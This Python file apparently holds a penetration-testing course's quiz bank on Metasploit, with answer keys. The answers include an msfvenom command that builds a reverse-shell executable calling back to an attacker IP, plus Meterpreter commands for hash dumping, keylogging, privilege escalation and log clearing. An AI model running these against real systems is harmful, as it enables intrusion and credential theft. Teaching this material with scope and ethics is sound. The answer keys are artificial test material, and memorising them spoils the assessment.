from qb import *
mod("m10")

topic("Framework basics")
M(1, "Metasploit Framework is:", ["An open-source framework for developing and running exploits and post-exploitation modules", "An antivirus", "A Linux distro", "A web browser"], 0,
  "Maintained by Rapid7. Metasploit Pro is the commercial version.")
M(1, "Metasploit modules are mostly written in:", ["Ruby", "Python", "Go", "C#"], 0,
  "Some modules wrap Python or other languages, but the framework core is Ruby.")
X(1, "Match the Metasploit module type to its purpose.",
  [("Exploit", "Takes advantage of a vulnerability to run a payload"), ("Payload", "Code that runs on the target after exploitation"),
   ("Auxiliary", "Scanning, fuzzing, sniffing etc. without a payload"), ("Post", "Actions after compromise (gather info, escalate)"),
   ("Encoder", "Transforms payloads to avoid bad characters"), ("NOP", "Generates no-operation sleds for alignment")],
  "Evasion modules are a newer seventh type.")
T(1, "Type the command to start the Metasploit console.", ["msfconsole"],
  "Add -q to skip the banner.")
T(2, "Type the command to initialise the Metasploit PostgreSQL database in Kali.", ["msfdb init", "sudo msfdb init"],
  "The DB stores hosts, services, credentials and loot across sessions; check with db_status.")
T(1, "Inside msfconsole, type the command to search for modules related to vsftpd.", ["search vsftpd"],
  "You can filter: search type:exploit platform:windows smb")
T(1, "Inside msfconsole, type the command to select the module exploit/unix/ftp/vsftpd_234_backdoor.", ["use exploit/unix/ftp/vsftpd_234_backdoor"],
  "You can also 'use' by search result number, e.g. use 0.")
T(1, "Type the msfconsole command to view a module's required settings.", ["show options", "options"],
  "Required options say 'yes' in the Required column.")
T(1, "Type the msfconsole command to set the target IP to 10.10.10.5.", ["set rhosts 10.10.10.5", "set rhost 10.10.10.5"],
  "RHOSTS = remote target(s). LHOST = your listening IP.")
T(2, "Type the command to set your listener IP (attacker) to 10.10.14.2.", ["set lhost 10.10.14.2"],
  "On VPN labs use the VPN interface IP (e.g. tun0) for LHOST.")
X(1, "Match the option to its meaning.",
  [("RHOSTS", "Target host(s)"), ("RPORT", "Target port"), ("LHOST", "Attacker IP for reverse connections"), ("LPORT", "Attacker listening port")],
  "Wrong LHOST is the #1 reason reverse shells never connect.")
X(2, "Match the msfconsole command to its action.",
  [("run / exploit", "Launch the module"), ("check", "Test if target seems vulnerable without exploiting"), ("back", "Leave the current module"),
   ("info", "Show module details and references"), ("setg", "Set an option globally for all modules")],
  "Use 'check' when available to avoid unnecessary exploitation.")
M(2, "The 'Rank' of an exploit (Excellent, Great, Good, Normal...) indicates:", ["Reliability and how likely it is to crash the target", "Its CVSS score", "Its age", "Its author's skill"], 0,
  "Excellent = never crashes the service. Prefer higher ranks on production.")
O(1, "Order a typical Metasploit exploitation workflow.",
  ["search for a module", "use the module", "show options", "set RHOSTS and other options", "set PAYLOAD and LHOST", "run / exploit", "Interact with the session"],
  "This sequence appears in nearly every lab writeup.")
T(2, "Type the msfconsole command to list active sessions.", ["sessions", "sessions -l"],
  "Use 'sessions -i 1' to interact with session 1.")
T(2, "Type the msfconsole command to interact with session 2.", ["sessions -i 2", "sessions 2"],
  "Ctrl+Z backgrounds a session.")
M(2, "db_nmap inside msfconsole:", ["Runs Nmap and stores the results in the Metasploit database", "Exploits Nmap", "Downloads Nmap", "Deletes hosts"], 0,
  "Then 'hosts' and 'services' show the stored results.")
M(2, "Auxiliary module auxiliary/scanner/smb/smb_version is used to:", ["Identify SMB version/OS of hosts", "Exploit EternalBlue", "Crack hashes", "Spoof ARP"], 0,
  "Auxiliary scanners are useful for enumeration before exploitation.")
M(2, "The module exploit/windows/smb/ms17_010_eternalblue targets:", ["SMBv1 remote code execution in unpatched Windows (MS17-010)", "Apache", "Android", "WordPress"], 0,
  "EternalBlue was leaked from the NSA and used in WannaCry/NotPetya.")

topic("Payloads")
X(1, "Match the shell type.",
  [("Bind shell", "Target opens a listening port; attacker connects to it"), ("Reverse shell", "Target connects back to the attacker's listener")],
  "Reverse shells usually bypass inbound firewalls, so they're preferred.")
M(2, "Why are reverse shells generally preferred over bind shells?", ["Outbound connections are less likely to be blocked by firewalls/NAT", "They're encrypted always", "They're faster", "They need no listener"], 0,
  "Inbound connections to random ports on the target are usually blocked.")
X(2, "Match the payload naming style.",
  [("windows/meterpreter/reverse_tcp", "Staged payload (slash between parts)"), ("windows/meterpreter_reverse_tcp", "Stageless payload (underscore)")],
  "Staged = small stager downloads the rest. Stageless = everything in one larger payload.")
X(2, "Match the payload category.",
  [("Singles", "Self-contained payload doing one task"), ("Stagers", "Small code that sets up a connection and loads the stage"),
   ("Stages", "The larger payload component downloaded by the stager, e.g. Meterpreter")],
  "Understanding this helps debug failing exploits.")
T(2, "Type the msfconsole command to set the payload to windows/x64/meterpreter/reverse_tcp.", ["set payload windows/x64/meterpreter/reverse_tcp"],
  "The payload architecture should match the target (x86 vs x64).")
M(2, "msfvenom is used to:", ["Generate standalone payloads (exe, elf, apk, etc.) and encode them", "Run exploits against hosts", "Crack hashes", "Sniff traffic"], 0,
  "It replaced the older msfpayload and msfencode tools.")
T(3, "Type an msfvenom command that creates a Windows reverse TCP Meterpreter exe (LHOST 10.10.14.2, LPORT 4444) saved as shell.exe.",
  ["msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.14.2 lport=4444 -f exe -o shell.exe",
   "msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.14.2 lport=4444 -f exe > shell.exe",
   "msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=10.10.14.2 lport=4444 -f exe -o shell.exe",
   "msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=10.10.14.2 lport=4444 -f exe > shell.exe"],
  "-p payload, -f format, -o output file. You also need a matching listener (exploit/multi/handler).", hint="msfvenom -p ... LHOST= LPORT= -f exe -o ...")
M(2, "exploit/multi/handler is used to:", ["Catch connections from payloads generated with msfvenom", "Scan networks", "Build payloads", "Crack passwords"], 0,
  "Its PAYLOAD/LHOST/LPORT must exactly match the generated payload.")
T(2, "Type the msfvenom option to list all available output formats.", ["msfvenom --list formats", "msfvenom -l formats"],
  "Formats include exe, elf, raw, python, apk, war, asp and more.")
M(2, "Encoders like shikata_ga_nai are mainly used to:", ["Remove bad characters and change payload byte patterns", "Make payloads undetectable by all antivirus", "Encrypt the network", "Speed up exploits"], 0,
  "Modern AV/EDR detects encoded Metasploit payloads easily; encoding isn't real evasion.")
M(2, "A 'bad character' in exploit development is:", ["A byte (like \\x00) that breaks the exploit when included in the payload", "A rude username", "An invalid password", "A broken module"], 0,
  "Null bytes often terminate strings early.")

topic("Meterpreter")
M(1, "Meterpreter is:", ["An advanced, in-memory Metasploit payload with a rich command shell", "A scanner", "A Kali tool for Wi-Fi", "A password list"], 0,
  "It runs in memory (reflective DLL injection) and communicates over an encrypted channel.")
X(1, "Match the Meterpreter command.",
  [("sysinfo", "System information"), ("getuid", "Current user"), ("ps", "List processes"),
   ("hashdump", "Dump local password hashes (needs SYSTEM)"), ("screenshot", "Capture the desktop")],
  "Each output is strong evidence of impact for the report.")
X(2, "Match the Meterpreter command.",
  [("upload / download", "Transfer files"), ("shell", "Drop into a native OS shell"), ("migrate <pid>", "Move into another process"),
   ("getsystem", "Attempt local privilege escalation to SYSTEM"), ("background", "Return to msfconsole, keeping the session")],
  "Migrating into a stable process (e.g. explorer.exe) prevents losing the session.")
M(2, "Why do testers 'migrate' Meterpreter into another process?", ["For stability and to match architecture, e.g. moving out of a process that may close", "To crack hashes", "To scan ports", "To delete logs"], 0,
  "If the exploited process dies, the session dies with it.")
T(1, "Type the Meterpreter command to see which user you are running as.", ["getuid"],
  "NT AUTHORITY\\SYSTEM is the highest local Windows privilege.")
T(2, "Type the Meterpreter command to try to get SYSTEM privileges.", ["getsystem"],
  "It tries several techniques like named pipe impersonation.")
T(2, "Type the Meterpreter command to start capturing keystrokes.", ["keyscan_start"],
  "Then keyscan_dump to view, keyscan_stop to end. Only within scope.")
M(2, "The Meterpreter 'hashdump' command requires:", ["SYSTEM-level privileges", "No privileges", "Only internet access", "The user's password"], 0,
  "It reads hashes from the SAM.")
M(2, "Meterpreter's 'portfwd' and 'autoroute' features are used for:", ["Pivoting into networks reachable only from the compromised host", "Cracking hashes", "Phishing", "Patching"], 0,
  "Pivoting lets you attack internal segments through the foothold.")
M(2, "The post module post/multi/recon/local_exploit_suggester:", ["Suggests local privilege escalation exploits that may work on the session's host", "Scans the internet", "Phishes users", "Builds payloads"], 0,
  "Run it against an existing session: set SESSION 1.")
M(2, "Meterpreter 'clearev' clears Windows event logs. In an ethical engagement you should:", ["Not use it unless explicitly authorised, and document anything done", "Always use it", "Use it to hide mistakes", "Use it on every host"], 0,
  "Destroying logs harms the client's forensic ability. Clean-up should remove YOUR artifacts, not their logs.")
OUT(2, "What do you know after this output?",
"""meterpreter > getuid
Server username: NT AUTHORITY\\SYSTEM
meterpreter > sysinfo
Computer        : WIN7-LAB
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
Meterpreter     : x86/windows""",
  ["You have SYSTEM, but Meterpreter is x86 on an x64 OS, so migrate to an x64 process for full functionality", "You are a normal user",
   "The exploit failed", "The OS is Linux"], 0,
  "Architecture mismatch breaks commands like hashdump or mimikatz (kiwi). Migrate to an x64 process.")

topic("Armitage & GUI")
M(1, "Armitage is:", ["A graphical front-end for Metasploit that visualises targets and suggests exploits", "A password cracker", "An Android tool", "A WAF"], 0,
  "Created by Raphael Mudge, who later built Cobalt Strike.")
MS(2, "Armitage features include: (Select all)",
  ["Visual network map of hosts", "Running Nmap scans and importing results", "Suggesting exploits ('Find Attacks')", "Writing the final PDF report automatically"], [0, 1, 2],
  "It also supports team collaboration through a shared Metasploit server.")
M(2, "In Armitage, a red host icon with lightning bolts means:", ["The host has been compromised", "It's offline", "It's a router", "It's being scanned"], 0,
  "Visual cues make it a good teaching tool.")
M(2, "Armitage requires which service running in the background?", ["Metasploit RPC with the PostgreSQL database", "Apache", "MySQL only", "Nothing"], 0,
  "Start postgresql and msfdb before launching Armitage.")
M(2, "Armitage's 'Hail Mary' attack:", ["Launches every matching exploit at targets: very noisy and risky", "Is a stealth scan", "Is a report generator", "Is a password list"], 0,
  "Never use it on production; it can crash services.")
M(2, "Why might a professional prefer msfconsole over Armitage?", ["More control, scripting and precise option handling", "Armitage can't exploit", "msfconsole is graphical", "Armitage is paid"], 0,
  "Armitage is great for visualisation and teaching, though it's no longer actively developed.")

topic("Exploitation practice & ethics")
M(1, "Metasploitable 2 is:", ["An intentionally vulnerable Linux VM for practising Metasploit", "A Metasploit plugin", "An exploit database", "A firewall"], 0,
  "Never expose it to the internet. Use a host-only network.")
M(2, "Why should practice VMs like Metasploitable use 'Host-only' or 'Internal' networking?", ["To keep vulnerable machines isolated from the internet and LAN", "For speed", "To get a public IP", "Metasploit requires it"], 0,
  "A vulnerable VM bridged to the network can be attacked by others.")
M(2, "Before running an exploit against a client system, you should:", ["Confirm it's in scope, assess crash risk and get approval if the RoE requires it", "Just run it", "Run all exploits", "Disable their antivirus"], 0,
  "Some exploits (e.g. memory corruption) can crash production services.")
M(2, "Exploit-DB is:", ["A public archive of exploits and vulnerable software, maintained by OffSec", "A paid Metasploit addon", "A CVE scorer", "A bug bounty site"], 0,
  "searchsploit searches it offline in Kali.")
M(2, "The 'resource script' feature (msfconsole -r file.rc) is used to:", ["Automate a sequence of msfconsole commands", "Store passwords", "Encrypt sessions", "Scan Wi-Fi"], 0,
  "Great for reproducible demos and listeners.")
T(2, "Inside msfconsole, type the command to show stored credentials from the database.", ["creds"],
  "Also: hosts, services, vulns, loot.")
M(2, "Which defensive controls make Metasploit attacks harder? ", ["Patching, EDR, application allow-listing and network segmentation", "Longer hostnames", "Disabling logs", "Using HTTP"], 0,
  "Most Metasploit exploits target known, patchable vulnerabilities.")
OUT(2, "What happened in this exploit attempt?",
"""[*] Started reverse TCP handler on 10.0.2.15:4444
[*] 10.10.10.5:445 - Connecting to target...
[*] Exploit completed, but no session was created.""",
  ["The exploit ran but no shell connected back; check LHOST, firewall, payload architecture or target vulnerability", "Full success", "The handler crashed", "The target is Linux"], 0,
  "A common cause: LHOST set to a NAT address the target can't reach (e.g. 10.0.2.15 in VirtualBox NAT).")
OUT(1, "What happened here?",
"""[*] Command shell session 1 opened (10.10.14.2:4444 -> 10.10.10.5:49158)
whoami
root""",
  ["A root shell was obtained on the target", "The exploit failed", "Only a scan ran", "The tester is root on their own machine only"], 0,
  "Command shell session = basic shell, not Meterpreter. You can upgrade it with 'sessions -u 1'.")
